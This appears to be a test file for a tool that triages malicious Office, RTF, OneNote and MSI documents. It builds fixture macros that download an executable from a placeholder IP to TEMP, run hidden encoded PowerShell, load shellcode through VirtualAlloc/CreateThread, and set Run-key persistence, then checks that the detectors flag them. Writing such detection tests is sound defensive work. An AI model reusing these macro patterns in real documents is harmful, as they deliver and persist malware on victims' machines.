const S_KEY = 0x2948, S_NUL = 0x19FF, S_REQ = 0x09FF, I2N = 0x1102, BIN = 0x1900;
export const MSI_SCHEMA = {
  Property: [['Property', S_KEY], ['Value', S_REQ]],
  CustomAction: [['Action', S_KEY], ['Type', 0x0102], ['Source', S_NUL], ['Target', S_NUL]],
  InstallExecuteSequence: [['Action', S_KEY], ['Condition', S_NUL], ['Sequence', I2N]],
  Binary: [['Name', S_KEY], ['Data', BIN]],
  Registry: [['Registry', S_KEY], ['Root', 0x0102], ['Key', S_REQ], ['Name', S_NUL], ['Value', S_NUL], ['Component_', S_REQ]],
  Shortcut: [['Shortcut', S_KEY], ['Directory_', S_REQ], ['Name', S_REQ], ['Component_', S_REQ], ['Target', S_REQ], ['Arguments', S_NUL]],
  File: [['File', S_KEY], ['Component_', S_REQ], ['FileName', S_REQ], ['FileSize', 0x0104], ['Version', S_NUL], ['Language', S_NUL], ['Attributes', I2N], ['Sequence', 0x0102]],
  Media: [['DiskId', 0x2102], ['LastSequence', 0x0102], ['DiskPrompt', S_NUL], ['Cabinet', S_NUL], ['VolumeLabel', S_NUL], ['Source', S_NUL]],
};
export const MSI_ROWS = {
  Property: [['ProductName', 'Baysec Test Product'], ['Manufacturer', 'Baysec'], ['ProductVersion', '1.2.3'], ['ProductCode', '{11111111-2222-3333-4444-555555555555}']],
  CustomAction: [['RunScript', 6 | 0x400 | 0x800, 'ScriptBin', 'Main'], ['LaunchCmd', 34 | 0x40, 'INSTALLDIR', 'cmd.exe /c whoami > %TEMP%\\w.txt'], ['SetProp', 51, 'FOO', 'bar'], ['InlineJs', 37, null, 'var s=new ActiveXObject("WScript.Shell");']],
  InstallExecuteSequence: [['CostInitialize', null, 800], ['RunScript', 'NOT Installed', 6500], ['LaunchCmd', null, 6600], ['InstallFinalize', null, 6700]],
  Binary: [['ScriptBin', '[binary]'], ['Payload', '[binary]']],
  Registry: [['reg1', 1, 'Software\\Microsoft\\Windows\\CurrentVersion\\Run', 'Updater', '[INSTALLDIR]upd.exe', 'Main']],
  Shortcut: [['sc1', 'StartupFolder', 'upd.lnk', 'Main', '[INSTALLDIR]upd.exe', '-silent']],
  File: [['upd.exe', 'Main', 'upd.exe', 4096, '1.0.0.0', '0', 512, 1]],
  Media: [[1, 1, null, '#data.cab', null, null]],
};
function buildMsi() {
  const strings = [];
  const sid = (s) => { if (s == null) return 0; let i = strings.indexOf(s); if (i < 0) { strings.push(s); i = strings.length - 1; } return i + 1; };
  const tableData = (cols, rows) => {
    const parts = [];
    cols.forEach(([, type], ci) => {
      for (const r of rows) {
        const v = r[ci];
        const isBin = (type & ~0x1000) === 0x0900;
        if (isBin) parts.push(le16(0));
        else if (type & 0x0800) parts.push(le16(sid(v)));
        else if ((type & 0xFF) === 4) parts.push(le32(v == null ? 0 : (v ^ 0x80000000) >>> 0));
        else parts.push(le16(v == null ? 0 : (v + 0x8000) & 0xFFFF));
      }
    });
    return cat(...parts);
  };
  const tableNames = Object.keys(MSI_SCHEMA);
  const files = [];
  for (const t of tableNames) files.push({ path: encodeMsiName(t, true), data: tableData(MSI_SCHEMA[t], MSI_ROWS[t]) });
  const colRows = [];
  for (const t of tableNames) MSI_SCHEMA[t].forEach(([n, type], i) => colRows.push([t, i + 1, n, type]));
  files.push({ path: encodeMsiName('_Columns', true), data: tableData([['Table', S_KEY], ['Number', 0x2102], ['Name', S_KEY], ['Type', 0x0102]], colRows) });
  files.push({ path: encodeMsiName('_Tables', true), data: tableData([['Name', S_KEY]], tableNames.map((t) => [t])) });
  const pool = [le32(1252)], data = [];
  for (const s of strings) { const b = enc(s); pool.push(le16(b.length), le16(1)); data.push(b); }
  files.push({ path: encodeMsiName('_StringPool', true), data: cat(...pool) });
  files.push({ path: encodeMsiName('_StringData', true), data: cat(...data) });
  files.push({ path: encodeMsiName('Binary.ScriptBin', false), data: enc('Function Main()\r\n CreateObject("WScript.Shell").Run "calc.exe"\r\nEnd Function\r\n') });
  files.push({ path: encodeMsiName('Binary.Payload', false), data: FAKE_EXE });
  files.push({ path: encodeMsiName('data.cab', false), data: cat(enc('MSCF'), new Uint8Array(60)) });
  files.push({ path: '\x05SummaryInformation', data: buildSummaryInfo([[1, 0x02, 1252], [2, 0x1E, 'Installation Database'], [7, 0x1E, 'x64;1033'], [9, 0x1E, '{AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE}'], [14, 0x03, 200], [15, 0x03, 2]]) });
  return cfbBuild(files, { '': '000C1084-0000-0000-C000-000000000046' });
}

const FX = {
  'vba_suspicious.doc': buildDoc(),
  'vba_suspicious.docm': buildDocm(),
  'vba_stomped.bin': cfbBuild(buildStompedVba()),
  'vba_protected.bin': cfbBuild(buildVbaProject([{ name: 'Module1', type: 'standard', source: 'Attribute VB_Name = "Module1"\nSub Hello()\n  MsgBox "hi"\nEnd Sub\n', pcode: pcodeWith('hi') }], { protect: true })),
  'xlm_exec.xls': buildXls(),
  'objects.rtf': buildRtf(),
  'embedded.one': buildOne(),
  'triage.msi': buildMsi(),
};


// ---------------------------------------------------------------------------
// Macro verdict fixtures: benign (forms, formatting helpers) and suspicious
// ---------------------------------------------------------------------------
const VB_DOC = (n) => `Attribute VB_Name = "${n}"\nAttribute VB_Base = "0{00020819-0000-0000-C000-000000000046}"\nAttribute VB_PredeclaredId = True\n`;
const VB_WORD = (n) => `Attribute VB_Name = "${n}"\nAttribute VB_Base = "1Normal.ThisDocument"\n`;
const VB_FORM = (n) => `Attribute VB_Name = "${n}"\nAttribute VB_Base = "0{11111111-2222-3333-4444-555555555555}{66666666-7777-8888-9999-000000000000}"\nAttribute VB_PredeclaredId = True\n`;
const formSrc = (n, ctrls) => VB_FORM(n) + 'Private Sub UserForm_Initialize()\n  Me.Caption = "Options"\nEnd Sub\n' +
  ctrls.map((c) => `Private Sub ${c}()\n  Me.Hide\n  Range("A1").Value = ${JSON.stringify(c)}\nEnd Sub\n`).join('');
export const MACRO_FIXTURES = {
  benign: {
    'benign_forms_addin.xlam.bin': [
      { name: 'ThisWorkbook', type: 'document', source: VB_DOC('ThisWorkbook') + 'Private Sub Workbook_Open()\n  AddMenu\nEnd Sub\n' },
      { name: 'Menu', type: 'standard', source: 'Attribute VB_Name = "Menu"\nSub Auto_Open()\n  AddMenu\nEnd Sub\nSub AddMenu()\n  Dim c\n  Set c = Application.CommandBars("Cell").Controls.Add\n  c.Caption = "Format table"\n  c.OnAction = "ShowOptions"\nEnd Sub\nSub ShowOptions()\n  dlgOptions.Show\nEnd Sub\nSub Auto_Close()\n  On Error Resume Next\n  Application.CommandBars("Cell").Reset\nEnd Sub\n' },
      { name: 'dlgOptions', type: 'form', source: formSrc('dlgOptions', ['cmdOK_Click', 'cmdCancel_Click', 'chkBold_Click', 'txtWidth_Change', 'cboStyle_Change', 'optLeft_Click', 'optRight_Click', 'UserForm_Activate', 'UserForm_QueryClose']) },
      { name: 'dlgAbout', type: 'form', source: formSrc('dlgAbout', ['cmdClose_Click', 'lblLink_Click', 'imgLogo_Click']) },
    ],
    'benign_format_helpers.bin': [
      { name: 'Helpers', type: 'standard', source: 'Attribute VB_Name = "Helpers"\nSub FormatTable()\n  With Selection\n    .Font.Bold = True\n    .Font.Name = "Calibri"\n    .Interior.Color = RGB(220, 230, 241)\n  End With\n  Application.ScreenUpdating = False\n  Application.Run "Helpers.AutoFitAll"\n  Application.ScreenUpdating = True\nEnd Sub\nSub AutoFitAll()\n  Dim ws\n  For Each ws In ActiveWorkbook.Worksheets\n    ws.Name = Replace(ws.Name, " ", "_")\n    ws.Columns.AutoFit\n  Next\n  MsgBox "Done" & Chr(13) & Chr(10) & Chr(34) & "ok" & Chr(34)\nEnd Sub\n' },
      { name: 'Sheet1', type: 'document', source: VB_DOC('Sheet1').replace('00020819', '00020820') + 'Private Sub Worksheet_Change(ByVal Target As Range)\n  If Target.Column = 2 Then Target.Offset(0, 1).Value = Now\nEnd Sub\n' },
    ],
    'benign_csv_export.bin': [
      { name: 'Export', type: 'standard', source: 'Attribute VB_Name = "Export"\nSub ExportCsv()\n  Dim f As Integer, r As Long\n  f = FreeFile\n  Open ThisWorkbook.Path & "\\\\export.csv" For Output As #f\n  For r = 1 To 10\n    Print #f, Cells(r, 1).Value & "," & Cells(r, 2).Value\n  Next\n  Close #f\nEnd Sub\n' },
      { name: 'dlgExport', type: 'form', source: formSrc('dlgExport', ['cmdExport_Click', 'cmdClose_Click']) },
    ],
    'benign_word_template.bin': [
      { name: 'ThisDocument', type: 'document', source: VB_WORD('ThisDocument') + 'Private Sub Document_New()\n  ActiveDocument.BuiltInDocumentProperties("Author") = Environ("USERNAME")\n  ActiveDocument.Fields.Update\nEnd Sub\nPrivate Sub Document_Open()\nEnd Sub\n' },
    ],
  },
  suspicious: {
    'mal_shell_powershell.bin': [
      { name: 'ThisWorkbook', type: 'document', source: VB_DOC('ThisWorkbook') + 'Private Sub Workbook_Open()\n  Dim s\n  Set s = CreateObject("WScript.Shell")\n  s.Run "powershell -w hidden -enc SQBFAFgA", 0\nEnd Sub\n' },
    ],
    'mal_download_drop.bin': [
      { name: 'Module1', type: 'standard', source: 'Attribute VB_Name = "Module1"\nSub AutoOpen()\n  Dim x, st\n  Set x = CreateObject("MSXML2.XMLHTTP")\n  x.Open "GET", "http://198.51.100.20/a.bin", False\n  x.send\n  Set st = CreateObject("ADODB.Stream")\n  st.Open\n  st.Type = 1\n  st.Write x.responseBody\n  st.SaveToFile Environ("TEMP") & "\\\\a.exe", 2\nEnd Sub\n' },
    ],
    'mal_shellcode.bin': [
      { name: 'ThisDocument', type: 'document', source: VB_WORD('ThisDocument') + 'Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal a As LongPtr, ByVal b As Long, ByVal c As Long, ByVal d As Long) As LongPtr\nPrivate Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal d As LongPtr, ByRef s As Any, ByVal l As Long) As LongPtr\nPrivate Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal a As Long, ByVal b As Long, ByVal c As LongPtr, ByVal d As Long, ByVal e As Long, ByRef f As Long) As LongPtr\nPrivate Sub Document_Open()\n  Dim buf, p\n  buf = Array(252, 72, 131)\n  p = VirtualAlloc(0, 4096, &H3000, &H40)\n  RtlMoveMemory p, buf(0), 3\n  CreateThread 0, 0, p, 0, 0, 0\nEnd Sub\n' },
    ],
    'mal_split_strings.bin': [
      { name: 'Module1', type: 'standard', source: 'Attribute VB_Name = "Module1"\nSub Auto_Open()\n  CreateObject("WScr" & "ipt.She" & "ll").Run "cmd /c calc", 0\nEnd Sub\n' },
    ],
  },
};
for (const grp of Object.values(MACRO_FIXTURES)) for (const [n, mods] of Object.entries(grp)) FX[n] = cfbBuild(buildVbaProject(mods.map((m) => ({ ...m, pcode: new Uint8Array(32) }))));

const wfi = process.argv.indexOf('--write-fixtures');
if (wfi > 0) {
  const dir = process.argv[wfi + 1];
  fs.mkdirSync(dir, { recursive: true });
  for (const [n, b] of Object.entries(FX)) fs.writeFileSync(path.join(dir, n), b);
  console.log('fixtures written to ' + dir);
}

const run = (id, bytes, ...args) => OPS.find((o) => o.id === id).func(hex(bytes), ...args);

// ===========================================================================
// 1) MS-OVBA compression round trip
// ===========================================================================
{
  const samples = [enc(''), enc('a'), enc('abcabcabcabcabcabc'), enc(MODULE1_SRC.repeat(5)), Uint8Array.from({ length: 9000 }, (_, i) => (i * 7) & 255)];
  for (const s of samples) {
    const r = decompressOvba(ovbaCompress(s));
    ok(`OVBA round trip ${s.length} bytes`, Buffer.from(r.data).equals(Buffer.from(s)) && !r.warnings.length, r.warnings.join(';'));
  }
  // MS-OVBA 3.2.1 example: "#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa"
  const spec = Buffer.from('01 2F B0 00 23 61 61 61 62 63 64 65 82 66 00 70 61 67 68 69 6A 01 38 08 61 6B 6C 00 30 6D 6E 6F 70 06 71 02 70 04 10 72 73 74 75 76 10 77 78 79 7A 00 3C'.replace(/ /g, ''), 'hex');
  eq('OVBA spec example 3.2.2 decompresses', Buffer.from(decompressOvba(new Uint8Array(spec)).data).toString('latin1'), '#aaabcdefaaaaghijaaaaaklaaamnopqaaaaaaaaaaaarstuvwxyzaaa');
  const bad = decompressOvba(Uint8Array.of(1, 0xFF, 0xBF, 0x01, 0xFF, 0xFF));
  ok('OVBA corrupt input gives warnings, no throw', bad.warnings.length > 0);
}

// ===========================================================================
// 2) CFB reader + property sets
// ===========================================================================
{
  const doc = parseCFB(FX['vba_suspicious.doc']);
  ok('CFB parses generated .doc', doc.ok && !doc.warnings.length, doc.warnings.join(';'));
  ok('CFB finds Macros/VBA/dir', !!findEntry(doc, 'Macros/VBA/dir'));
  eq('CFB root CLSID name', doc.root.clsidName, 'Microsoft Word 97-2003 Document (Word.Document.8)');
  eq('CFB object storage CLSID', findEntry(doc, 'ObjectPool/_1600000000').clsid, '0003000C-0000-0000-C000-000000000046');
  const props = readOleProperties(doc).summary;
  eq('SummaryInformation title/author/lastSavedBy', [props.title, props.author, props.lastSavedBy, props.template, props.revisionNumber], ['Quarterly report', 'Alice', 'Mallory', 'Normal.dotm', '7']);
  eq('SummaryInformation dates and pages', [props.created, props.lastSaved, props.numPages, props.codepage], ['2024-01-02T03:04:05Z', '2024-02-03T04:05:06Z', 3, 1252]);
  // corrupt: cyclic FAT chain must terminate with a warning
  const cyc = new Uint8Array(FX['vba_protected.bin']);
  const dv = new DataView(cyc.buffer);
  const firstDir = dv.getUint32(0x30, true);
  dv.setInt32(512 + firstDir * 4, firstDir, true); // dir sector points to itself
  const c2 = parseCFB(cyc);
  ok('CFB cyclic chain terminates with warning', c2.warnings.some((w) => /cyclic/i.test(w)), c2.warnings.join(';'));
  const tr = parseCFB(FX['vba_suspicious.doc'].subarray(0, 1536));
  ok('CFB truncated file degrades gracefully', Array.isArray(tr.warnings) && tr.warnings.length > 0);
  ok('CFB non-CFB input rejected', !parseCFB(enc('hello world'.repeat(60))).ok);
}

// ===========================================================================
// 3) VBA extraction, protection, stomping
// ===========================================================================
{
  const doc = parseCFB(FX['vba_suspicious.doc']);
  const v = extractVba(doc);
  eq('VBA one project with two modules', v.projects.map((p) => p.modules.map((m) => [m.name, m.type])), [[['ThisDocument', 'document/class'], ['Module1', 'standard']]]);
  const m1 = v.projects[0].modules.find((m) => m.name === 'Module1');
  eq('VBA Module1 source byte-exact', m1.source, MODULE1_SRC.replace(/\n/g, '\r\n'));
  ok('VBA no stomping on consistent module', !v.projects[0].modules.some((m) => m.stomping));
  eq('VBA project name / codepage', [v.projects[0].dir.project.name, v.projects[0].dir.project.codepage], ['VBAProject', 1252]);
  eq('VBA unprotected project', [v.projects[0].project.protection.passwordProtected, v.projects[0].project.protection.userProtected, v.projects[0].project.protection.visible], [false, false, true]);
  const pr = extractVba(parseCFB(FX['vba_protected.bin'])).projects[0].project.protection;
  eq('VBA protected project (DPB / CMG / GC)', [pr.passwordProtected, pr.userProtected, pr.hostProtected, pr.vbeProtected, pr.visible], [true, true, true, true, false]);
  const d = decryptProjectValue(encryptProjectValue(enc('secret data'), 0x2C));
  eq('PROJECT data decryption round trip', Buffer.from(d.data).toString('latin1'), 'secret data');
  const st = extractVba(parseCFB(FX['vba_stomped.bin'])).projects[0].modules;
  ok('stomping: Module1 flagged (attributes only + orphan literals)', !!st.find((m) => m.name === 'Module1').stomping, JSON.stringify(st.map((m) => m.stomping)));
  ok('stomping: Module2 flagged (source missing)', /missing/.test(st.find((m) => m.name === 'Module2').stomping?.reason || ''));
  ok('stomping: ThisDocument not flagged', !st.find((m) => m.name === 'ThisDocument').stomping);
}

// ===========================================================================
// 4) Macro triage
// ===========================================================================
{
  const t = triageVba([{ name: 'ThisDocument', source: THISDOC_SRC }, { name: 'Module1', source: MODULE1_SRC }]);
  const ae = t.autoExec.map((a) => a.keyword).sort();
  eq('triage auto-exec triggers', ae, ['AutoOpen', 'Document_Open']);
  const kws = new Set(Object.values(t.suspicious).flat().map((e) => e.keyword.toLowerCase()));
  // keyword set reported by the reference macro scanner on the same code (Hex/Base64/IOC rows excluded)
  const ref = ['environ', 'windows', 'shell', 'wscript.shell', 'run', 'create', 'powershell', 'noprofile', 'executionpolicy', 'encodedcommand', 'createobject', 'getobject', 'lib', 'urldownloadtofilea', 'chr', 'strreverse', 'createtextfile'];
  const missing = ref.filter((k) => !kws.has(k));
  eq('triage covers reference keyword set', missing, []);
  ok('triage groups present', ['Process execution', 'Download / network', 'PowerShell', 'Win32 API declarations', 'WMI', 'Registry', 'Obfuscation', 'Environment probing / anti-sandbox', 'File system'].every((g) => t.suspicious[g]), Object.keys(t.suspicious).join(','));
  ok('triage IoC URL', t.iocs.urls.includes('http://192.0.2.10/files/update.exe'), t.iocs.urls.join(' '));
  ok('triage IoC IP', t.iocs.ips.includes('192.0.2.10'));
  ok('triage IoC executables', ['update.exe', 'calc.exe', 'a.vbs', 'a.js'].every((x) => t.iocs.executables.some((e) => e.endsWith(x))), t.iocs.executables.join(','));
  const dec = Object.fromEntries(t.decoded.map((x) => [x.kind, x.decoded]));
  eq('decode hex string', t.decoded.find((x) => x.kind === 'Hex string')?.decoded, 'https://example.com/a.js');
  eq('decode StrReverse', dec.StrReverse, 'download.exe');
  ok('decode Base64 UTF-16 PowerShell', /DownloadString\("http:\/\/example\.com\/p\.ps1"\)/.test(dec['Base64 string'] || ''), dec['Base64 string']);
  ok('decode Chr() concatenation', (dec['Chr() concatenation'] || '').startsWith('cmd.exe /c '), dec['Chr() concatenation']);
  ok('decoded URL feeds IoCs', t.iocs.urls.includes('https://example.com/a.js'));
  eq('verdict high', t.verdict.level, 'high');
  eq('Chr with arithmetic', decodeStrings('x = Chr(100+4) & Chr(&H74) & Chr(232 Xor 156) & "p"')[0]?.decoded, 'http');
  eq('benign module verdict', triageVba([{ name: 'M', source: 'Sub Foo()\n x = 1 + 2\nEnd Sub\n' }]).verdict.level, 'low');
}

// ===========================================================================
// 4b) Macro verdicts: benign forms / helpers stay low, suspicious go high
// ===========================================================================
{
  for (const n of Object.keys(MACRO_FIXTURES.benign)) {
    const a = analyzeOfficeFile(FX[n]);
    const t = a.vbaTriage;
    ok(`benign macro verdict low: ${n}`, t && t.verdict.level === 'low', t && t.verdict.line);
    ok(`benign: no control handler counted as auto-exec: ${n}`, t.autoExec.every((x) => !/_(Click|Change|Initialize|Activate|QueryClose)$/.test(x.keyword) || /^Workbook_/.test(x.keyword)), t.autoExec.map((x) => x.keyword).join(','));
    ok(`benign: no high finding: ${n}`, !a.findings.some((f) => f.severity === 'high' || f.severity === 'critical'), a.findings.filter((f) => f.severity === 'high').map((f) => f.title).join(' | '));
  }
  const forms = analyzeOfficeFile(FX['benign_forms_addin.xlam.bin']).vbaTriage;
  eq('forms add-in: lifecycle triggers only', forms.autoExec.map((x) => x.keyword).sort(), ['Auto_Close', 'Auto_Open', 'Workbook_Open']);
  ok('forms add-in: control handlers listed as event handlers', forms.eventHandlers.length >= 12 && forms.eventHandlers.some((e) => e.keyword === 'cmdOK_Click' && /UserForm/.test(e.kind)), JSON.stringify(forms.eventHandlers.slice(0, 3)));
  ok('forms add-in: no capability from bare keywords', Object.keys(forms.behaviours).length === 0, JSON.stringify(forms.behaviours));
  const helpers = analyzeOfficeFile(FX['benign_format_helpers.bin']).vbaTriage;
  ok('helpers: bare Name / Run / Replace are not capabilities', !helpers.suspicious['File system'] && !helpers.suspicious['Process execution']?.some((e) => e.keyword === 'Run'), JSON.stringify(Object.keys(helpers.suspicious)));
  ok('helpers: Worksheet_Change is an event handler', helpers.eventHandlers.some((e) => e.keyword === 'Worksheet_Change') && !helpers.autoExec.length);
  ok('helpers: common Chr() not an obfuscation flood', helpers.obfuscation.chrCallsUncommon === 0 && !helpers.obfuscation.heavy);
  const word = analyzeOfficeFile(FX['benign_word_template.bin']).vbaTriage;
  ok('word template: empty Document_Open marked empty', word.autoExec.some((x) => x.keyword === 'Document_Open' && x.empty));
  const want = { 'mal_shell_powershell.bin': 'execution', 'mal_download_drop.bin': 'download', 'mal_shellcode.bin': 'injection', 'mal_split_strings.bin': 'execution' };
  for (const [n, beh] of Object.entries(want)) {
    const a = analyzeOfficeFile(FX[n]);
    const t = a.vbaTriage;
    ok(`suspicious macro verdict high: ${n}`, t.verdict.level === 'high' && /^Macros run automatically on open/.test(t.verdict.line) && !/HIGH RISK|SUSPICIOUS/.test(t.verdict.line), t.verdict.line);
    ok(`suspicious: ${beh} evidence listed: ${n}`, t.behaviours[beh] && t.behaviours[beh].evidence.length > 0 && t.verdict.evidence.length > 0, JSON.stringify(t.behaviours));
    ok(`suspicious: high finding: ${n}`, a.findings.some((f) => f.severity === 'high'));
  }
  ok('download+drop: drop evidence too', !!analyzeOfficeFile(FX['mal_download_drop.bin']).vbaTriage.behaviours.drop);
  // stomping is MEDIUM with the false-positive caveat
  const st = analyzeOfficeFile(FX['vba_stomped.bin']);
  const sf = st.findings.filter((f) => /stomping/i.test(f.title));
  ok('stomping finding is medium with caveat', sf.length && sf.every((f) => f.severity === 'medium' && /false positives/.test(f.detail)), JSON.stringify(sf));
  // a domain is not a .com executable; a .com path is
  const io = triageVba([{ name: 'M', source: 'Sub X()\n u = "https://example.com/x"\n v = "mail example.com today"\n w = "C:\\\\Temp\\\\evil.com"\nEnd Sub\n' }]).iocs;
  ok('example.com is not an executable', !io.executables.some((e) => /example\.com/i.test(e)), io.executables.join(','));
  ok('C:\\Temp\\evil.com is an executable', io.executables.some((e) => /evil\.com$/i.test(e)), io.executables.join(','));
  const vt = run('vba_triage', FX['benign_forms_addin.xlam.bin']);
  ok('vba_triage report: findings before details, event handlers section', vt.indexOf('Findings') > 0 && vt.indexOf('Findings') < vt.indexOf('Auto-execution triggers') && /Event handlers \(not auto-execution/.test(vt), vt.slice(0, 600));
}

// ===========================================================================
// 5) XLM (BIFF8)
// ===========================================================================
{
  const c = parseCFB(FX['xlm_exec.xls']);
  const x = parseBiffWorkbook(readStream(c, 'Workbook'));
  eq('XLM sheets / types / visibility', x.sheets.map((s) => [s.name, s.type, s.visibility]), [['Macro1', 'Excel 4.0 macro sheet', 'very hidden'], ['Sheet1', 'worksheet', 'visible']]);
  eq('XLM Auto_Open defined name', x.definedNames.map((n) => [n.name, n.formula, n.autoExec]), [['Auto_Open', 'Macro1!$A$1', true]]);
  eq('XLM formulas', x.formulas.map((f) => f.cell + ' ' + f.formula), [
    'A1 =EXEC("calc.exe")',
    'A2 =CALL("Kernel32","CreateDirectoryA","JCJ","C:\\Temp\\x",0)',
    'A3 =REGISTER("urlmon","URLDownloadToFileA","JJCCJJ","DL")',
    'A4 =CHAR(104)&CHAR(116)',
    'A5 =HALT()',
  ]);
  const rep = run('xlm_macros', FX['xlm_exec.xls']);
  ok('xlm_macros report lists high-risk functions', /High-risk:\s+EXEC, CALL, REGISTER/.test(rep), rep);
  const a = analyzeOfficeFile(FX['xlm_exec.xls']);
  ok('analyze: very hidden macro sheet finding', a.findings.some((f) => f.severity === 'high' && /Very hidden sheet "Macro1"/.test(f.title)));
  ok('analyze: auto-run name finding', a.findings.some((f) => /Auto-run defined name Auto_Open/.test(f.title)));
}

// ===========================================================================
// 6) OLE embedded objects (.doc) and DDE heuristic
// ===========================================================================
{
  const a = analyzeOfficeFile(FX['vba_suspicious.doc']);
  eq('doc format', a.format, 'Word 97-2003 document (.doc / .dot)');
  const o = a.objects.find((x) => x.native);
  eq('Ole10Native fields', [o.native.fileName, o.native.sourcePath, o.native.tempPath, o.native.payload.length], ['invoice.exe', 'C:\\Users\\bob\\invoice.exe', 'C:\\Users\\bob\\AppData\\Local\\Temp\\invoice.exe', FAKE_EXE.length]);
  eq('Ole10Native payload md5', o.native.hashes.md5, md5(FAKE_EXE));
  eq('CompObj ProgID', o.compObj.progId, 'Package');
  ok('critical finding for embedded exe', a.findings.some((f) => f.severity === 'critical' && /invoice\.exe/.test(f.title)));
  ok('legacy .doc DDEAUTO found (heuristic)', a.docFields.some((f) => f.kind === 'DDEAUTO' && /cmd\.exe/.test(f.instruction)));
  const payload = run('ole_embedded_objects', FX['vba_suspicious.doc'], '0', 'hex');
  eq('ole_embedded_objects returns payload hex', payload, hex(FAKE_EXE));
  const ls = run('ole_streams', FX['vba_suspicious.doc']);
  ok('ole_streams lists module stream', /Macros\/VBA\/Module1/.test(ls) && /\\x01Ole10Native/.test(ls), ls.slice(0, 500));
  const dump = run('ole_streams', FX['vba_suspicious.doc'], 'ObjectPool/_1600000000/\\x01Ole10Native', 'hex');
  ok('ole_streams dumps a stream by path', dump.includes(hex(FAKE_EXE)));
  const vx = run('vba_extract', FX['vba_suspicious.doc']);
  ok('vba_extract prints full Module1 source', vx.includes('CreateTextFile("C:\\Users\\Public\\a.vbs")') && vx.includes('End Sub'));
  const vt = run('vba_triage', FX['vba_suspicious.doc']);
  ok('vba_triage summary line (level high, no verdict phrase)', /Summary:\s+Macros run automatically on open[^\n]*\(level: high\)/.test(vt) && !/HIGH RISK|SUSPICIOUS:/.test(vt), vt.slice(0, 800));
}

// ===========================================================================
// 7) OOXML (.docm): external relationships, fields, VBA, props
// ===========================================================================
{
  const a = analyzeOfficeFile(FX['vba_suspicious.docm']);
  eq('docm container', a.container, 'ooxml');
  const ext = Object.fromEntries(a.ooxml.external.map((e) => [e.category, e.target]));
  eq('remote template injection', ext['Remote template injection'], 'https://example.com/templates/report.dotm');
  eq('external OLE link', ext['External OLE object link'], 'http://192.0.2.5/obj.doc');
  eq('UNC remote image', ext['Remote image'], '\\\\198.51.100.9\\share\\p.png');
  eq('hyperlink', ext.Hyperlink, 'https://example.com/info');
  eq('external rel severities', a.ooxml.external.map((e) => e.severity).sort(), ['high', 'high', 'info', 'medium']);
  eq('Word fields', a.ooxml.fields.map((f) => [f.kind, f.severity]), [['DDEAUTO', 'high'], ['INCLUDEPICTURE', 'medium']]);
  ok('complex field joined across runs', a.ooxml.fields[1].instruction.includes('"http://example.com/a.png"'));
  eq('VBA from vbaProject.bin', a.vba.projects[0].modules.map((m) => m.name), ['ThisDocument', 'Module1']);
  eq('customUI onLoad', a.ooxml.customUI[0].callbacks, [{ attribute: 'onLoad', macro: 'Module1.RibbonLoad' }]);
  eq('activeX classid', a.ooxml.activeX[0].classid, '8BD21D40-EC42-11CE-9E0D-00AA006002F3');
  eq('core/app props', [a.ooxml.coreProps.creator, a.ooxml.coreProps.lastModifiedBy, a.ooxml.appProps.company, a.ooxml.appProps.template], ['Alice', 'Mallory', 'Example Corp', 'Normal.dotm']);
  ok('macroEnabled type recognised', a.ooxml.macroEnabledType);
  const rep = run('ooxml_triage', FX['vba_suspicious.docm']);
  ok('ooxml_triage report', /Remote template injection: https:\/\/example\.com\/templates\/report\.dotm/.test(rep));
  eq('classify frame rel', classifyExternalRel({ Type: 'x/frame', Target: 'http://e.com/f.html' }).category, 'External frame');
  eq('fldSimple + nested field', extractWordFields('<w:fldSimple w:instr="DDE a b"/><w:fldChar w:fldCharType="begin"/><w:instrText>IF 1</w:instrText><w:fldChar w:fldCharType="begin"/><w:instrText>QUOTE 1</w:instrText><w:fldChar w:fldCharType="end"/><w:fldChar w:fldCharType="end"/>').map((f) => f.kind), ['DDE', 'QUOTE', 'IF']);
}

// ===========================================================================
// 8) RTF
// ===========================================================================
{
  const r = analyzeRtf(FX['objects.rtf']);
  eq('RTF object count', r.objects.length, 3);
  eq('RTF object classes', r.objects.map((o) => o.ole1 && o.ole1.className), ['Package', 'Equation.3', 'OLE2Link']);
  const p = r.objects[0].package;
  eq('RTF package fields', [p.fileName, p.sourcePath, p.tempPath], ['report.hta', 'C:\\x\\report.hta', 'C:\\Temp\\report.hta']);
  eq('RTF package payload md5', p.hashes.md5, md5(enc('<html><script>new ActiveXObject("WScript.Shell").Run("calc")</script></html>')));
  ok('RTF junk hex chars counted', r.objects[0].nonHexDropped > 0);
  ok('RTF \\bin object decoded', r.objects[1].obfuscation.bin === 1 && r.objects[1].cfb && r.objects[1].cfb.clsid === '0002CE02-0000-0000-C000-000000000046');
  eq('RTF URL moniker', r.objects[2].monikers.map((m) => m.url), ['http://203.0.113.4/payload.hta']);
  eq('RTF template', r.template, 'http://example.com/t.dotm');
  const titles = r.indicators.map((i) => i.title).join(' | ');
  ok('RTF indicators', /Equation Editor/.test(titles) && /OLE2Link/.test(titles) && /listoverridecount/.test(titles) && /Remote template/.test(titles) && /Field DDEAUTO/.test(titles), titles);
  ok('RTF OLE2Link + URL moniker is critical', r.indicators.some((i) => i.severity === 'critical' && /OLE2Link/.test(i.title)));
  const pl = run('rtf_objects', FX['objects.rtf'], '0', 'text');
  ok('rtf_objects returns package payload', pl.startsWith('<html><script>'));
  ok('rtf_objects rejects non-RTF', run('rtf_objects', enc('not rtf at all')).startsWith('Error: '));
  // tokenizer robustness: unbalanced braces, \bin past EOF, \'hh quirk
  const q = analyzeRtf(enc("{\\rtf1{\\object{\\*\\objdata 0105A\\'41000002}}}}}"));
  eq("RTF \\'hh quirk drops odd digit", hex(q.objects[0].raw), '0105000002');
  ok('RTF \\bin past EOF warns', analyzeRtf(enc('{\\rtf1{\\*\\objdata \\bin999 AB')).warnings.length > 0);
}

// ===========================================================================
// 9) OneNote
// ===========================================================================
{
  eq('OneNote detection', detectOneNote(FX['embedded.one']), 'one');
  const o = analyzeOneNote(FX['embedded.one']);
  eq('OneNote embedded count', o.embedded.length, 2);
  eq('OneNote payload md5s', o.embedded.map((e) => e.hashes.md5), [md5(FAKE_EXE), md5(enc('<script>alert(1)</script>'))]);
  ok('OneNote footer verified', o.embedded.every((e) => e.footerOk));
  ok('OneNote file name / URL evidence', o.strings.fileNames.includes('invoice.hta') && o.strings.urls.includes('https://example.com/doc'));
